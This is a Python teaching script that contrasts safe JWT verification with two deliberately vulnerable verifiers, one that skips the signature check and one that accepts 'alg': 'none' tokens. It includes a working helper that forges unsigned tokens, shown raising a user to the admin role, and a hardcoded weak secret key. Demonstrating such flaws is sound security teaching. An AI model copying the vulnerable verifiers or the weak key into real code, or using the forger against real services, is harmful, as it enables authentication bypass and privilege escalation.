
import jwt
import json
import base64
import datetime

SECRET_KEY = "123"


def create_jwt(user_id: int, username: str, role: str) -> str:
    """Creates a signed JWT token upon user login."""
    payload = {
        "user_id": user_id,
        "username": username,
        "role": role,
        "iat": datetime.datetime.now(datetime.timezone.utc),
        "exp": datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(minutes=30),
    }
    return jwt.encode(payload, SECRET_KEY, algorithm="HS256")


def verify_jwt_safe(token: str) -> dict:
    """SAFE: Verifies the cryptographic signature and expiration."""
    try:
        data = jwt.decode(token, SECRET_KEY, algorithms=["HS256"])
        return {"valid": True, "data": data}
    except jwt.ExpiredSignatureError:
        return {"valid": False, "error": "Token expired"}
    except jwt.InvalidTokenError as e:
        return {"valid": False, "error": f"Invalid token: {e}"}


def verify_jwt_unsafe_no_sig(token: str) -> dict:
    """BREAK #2: Decodes payload without verifying the signature!"""
    data = jwt.decode(token, options={"verify_signature": False})
    return {"valid": True, "data": data}


def verify_jwt_unsafe_none_alg(token: str) -> dict:
    """BREAK #3: Explicitly allows unsigned ('alg': 'none') tokens!"""
    data = jwt.decode(token, key="", algorithms=["none"], options={"verify_signature": False})
    return {"valid": True, "data": data}


def forge_unsigned_jwt(payload: dict) -> str:
    """Helper to craft a malicious unsigned JWT (Header.Payload.) with no signature."""
    def b64url(data: dict) -> str:
        raw = json.dumps(data, separators=(",", ":")).encode("utf-8")
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("utf-8")

    header = {"alg": "none", "typ": "JWT"}
    return f"{b64url(header)}.{b64url(payload)}."


if __name__ == "__main__":
    # 1. Normal Login Flow
    token = create_jwt(user_id=101, username="alex", role="user")
    print("1. Valid Token Created:\n", token, "\n")
    print("2. Safe Server Verification:\n", verify_jwt_safe(token), "\n")

    # 3. Demonstrating Break #3: Unsigned JWT Attack
    fake_admin_token = forge_unsigned_jwt({"user_id": 101, "username": "alex", "role": "admin"})
    print("3. Forged Unsigned Token:\n", fake_admin_token, "\n")
    print("4. Safe Server Blocks Unsigned Token:\n", verify_jwt_safe(fake_admin_token), "\n")
    print("5. Vulnerable Server Accepts Unsigned Token:\n", verify_jwt_unsafe_none_alg(fake_admin_token))
